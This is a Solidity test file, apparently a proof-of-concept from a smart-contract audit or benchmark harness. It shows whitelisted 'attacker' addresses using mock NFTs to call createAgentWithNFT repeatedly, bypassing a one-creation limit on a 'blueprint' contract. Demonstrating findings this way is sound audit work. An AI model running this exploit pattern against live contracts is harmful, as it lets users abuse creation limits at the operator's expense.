// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L05_r1 is ExhibitHarness {
    function _createViaNFT(address who, bytes32 pid, uint256 tokenId) private {
        vm.prank(who);
        bool ok = _bypass(
            "whitelistedUserRepeatsNFTAgentCreation",
            address(blueprint),
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                pid,
                "proposal",
                address(0),
                "server",
                tokenId
            )
        );
        assertTrue(ok, "createAgentWithNFT bypass failed");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker1 = address(0xB0B1);
        address attacker2 = address(0xB0B2);

        blueprint.addWhitelistAddress(attacker1);
        blueprint.addWhitelistAddress(attacker2);

        nft.mint(attacker1, 1);
        nft.mint(attacker1, 2);
        nft.mint(attacker2, 3);
        nft.mint(attacker2, 4);

        bytes32 p1 = keccak256("project-1");
        bytes32 p2 = keccak256("project-2");
        bytes32 p3 = keccak256("project-3");
        bytes32 p4 = keccak256("project-4");

        _createViaNFT(attacker1, p1, 1);
        _createViaNFT(attacker1, p2, 2);
        _createViaNFT(attacker2, p3, 3);
        _createViaNFT(attacker2, p4, 4);

        assertEq(blueprint.totalDeploymentRequest(), 4, "repeated NFT agent creation did not occur");
        assertEq(blueprint.getLatestUserProjectID(attacker1), p2, "attacker1 second creation missing");
        assertEq(blueprint.getLatestUserProjectID(attacker2), p4, "attacker2 second creation missing");
    }
}
